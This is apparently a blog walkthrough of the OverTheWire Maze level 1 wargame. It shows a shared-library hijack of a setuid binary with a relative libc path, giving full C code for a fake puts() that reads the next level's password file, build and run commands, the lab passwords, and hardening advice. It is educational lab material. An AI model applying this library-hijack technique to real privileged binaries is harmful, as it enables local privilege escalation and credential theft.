---
title: "OverTheWire Maze — Level 0 → 1"
description: "A step by step tutorial for OverTheWire Maze Level 0 → 1."
pubDate: "2025-03-01"
slug: "overTheWire-Maze-Level-0-to-1"
category: "Reverse Engineering"
series: "maze"
seriesOrder: 1
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "ld-preload", "elf-internals", "suid", "ssh"]
officialUrl: "https://overthewire.org/wargames/maze/maze1.html"
comments: true
readingTime: 4
---

## Login

Use the password from Level 0.

```bash
ssh maze1@maze.labs.overthewire.org -p 2225
# password: hashaachon
```

You’ll find the setuid binary here:

```bash
/maze/maze1
```

Running it directly shows:

```
/maze/maze1: error while loading shared libraries: ./libc.so.4:
cannot open shared object file: No such file or directory
```

---

## Task

Exploit `maze1` to leak the next password (**/etc/maze\_pass/maze2**).

The binary is tiny; decompiled pseudo-code looks like:

```c
int main(void){
  puts("Hello World!\n");
  return 0;
}
```

So the trick isn’t inside complex logic — it’s in **how the binary loads its C library**.

---

## A little bit of Theory

When an ELF executable starts, the Linux kernel maps the interpreter (`/lib/ld-linux.so.2`) and hands control to it before `main()` runs. The dynamic linker reads the binary's `.dynamic` section (`DT_NEEDED` entries) to locate every required shared library.

```text
  readelf -d /maze/maze1
    └── (NEEDED) Shared library: [./libc.so.4]   ◀── relative path baked into ELF!

  cd /tmp && /maze/maze1
    └── ld-linux.so.2 resolves "./libc.so.4" relative to CWD (/tmp)
    └── loads /tmp/libc.so.4 with euid=maze2 (SUID stays active!)
    └── main() invokes puts@plt ──▶ executes our puts() as maze2
```

* **Why SUID doesn't block this like `LD_PRELOAD`:** Normally, when `euid != ruid`, the kernel sets `AT_SECURE=1` so `ld.so` ignores attacker-controlled environment variables (`LD_PRELOAD`, `LD_LIBRARY_PATH`). Here, however, the relative path `./libc.so.4` is **hardcoded directly inside the binary's own `DT_NEEDED` header** rather than coming from the environment—so the dynamic linker trusts it and searches the caller's current working directory!
* **Companion static inspection:** Before writing any C code, confirm the exact SONAME and 32-bit ELF class with `readelf -d /maze/maze1 | grep NEEDED` and `file /maze/maze1`, and verify which symbols `maze1` imports via `nm -D /maze/maze1` or `objdump -T /maze/maze1` (showing `puts`).
* **Symbol interposition:** By exporting our own `puts(const char *)` inside a 32-bit shared object named `libc.so.4` placed in `/tmp`, the linker binds `puts@plt` directly to our implementation, which runs inside `maze1`'s elevated `euid=maze2` context.

---

## Solution

1. Write a fake `libc.so.4` that implements `puts()`:

```c
// hookputs.c
#define _GNU_SOURCE
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int puts(const char *message){
    FILE *fp;
    char buffer[64] = {0};

    fp = fopen("/etc/maze_pass/maze2", "r");
    if (fp){
        fread(buffer, 1, sizeof(buffer)-1, fp);
        fclose(fp);
        printf("The password is %s", buffer);
    } else {
        printf("Could not open password file\n");
    }

    // still print something so we see the program flow
    return printf("Hooked %s\n", message);
}
```

2. Compile it as a 32-bit shared object named **`libc.so.4`**:

```bash
gcc -m32 -fPIC -c hookputs.c
ld -shared -m elf_i386 -o libc.so.4 hookputs.o
```

> Tip: If `-m32` isn’t available, try without it; the OTW toolchain usually supports 32-bit builds.

3. Drop the library where you run the binary (e.g., `/tmp`) and execute:

```bash
cp libc.so.4 /tmp/
cd /tmp
/maze/maze1
```

Expected output:

```
The password is fooghihahr
Hooked Hello World!
```

That `fooghihahr` is the password for **maze2** ✅

---

## Troubleshooting

* **“cannot open shared object file”** → ensure the file is named exactly `libc.so.4` and you’re running `/maze/maze1` **from the directory that contains it** (e.g., `/tmp`).
* **No 32-bit toolchain** → try compiling without `-m32`.
* **Nothing printed** → add debug `printf`s in `puts()` to confirm it runs; also verify the path `/etc/maze_pass/maze2`.
* **Undefined symbols at runtime (`__libc_start_main`)** → if your shared library omits standard C runtime dependencies, link against real libc with `gcc -m32 -shared -fPIC hookputs.c -o libc.so.4` so `fopen`/`printf` resolve cleanly without symbol errors.

---

## Defensive Takeaway: Hardening ELF Library Search Paths

Relative `DT_NEEDED` entries, empty `RPATH`/`RUNPATH` tokens (like `RPATH=.:/usr/lib` or trailing `:`), and `$ORIGIN` paths inside setuid binaries are classic local privilege-escalation vectors because they let unprivileged callers dictate which `.so` file gets mapped into a privileged address space.

**Build-time hygiene for production ELFs:**
* Never link privileged binaries against relative library paths; audit compiled artifacts in CI using `readelf -d <bin> | grep -E 'NEEDED|RPATH|RUNPATH'` to reject any relative path, `.` entry, or writable directory.
* Prefer `DT_RUNPATH` with absolute root-owned system directories (`/usr/lib`, `/lib`), keep library directories `0755 root:root`, and avoid unnecessary setuid binaries in favor of narrow Linux capabilities or privilege-separated services.

---

**Congrats 🎉** You’ve hooked `puts()` and grabbed the password for **maze2**. Let’s move on!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

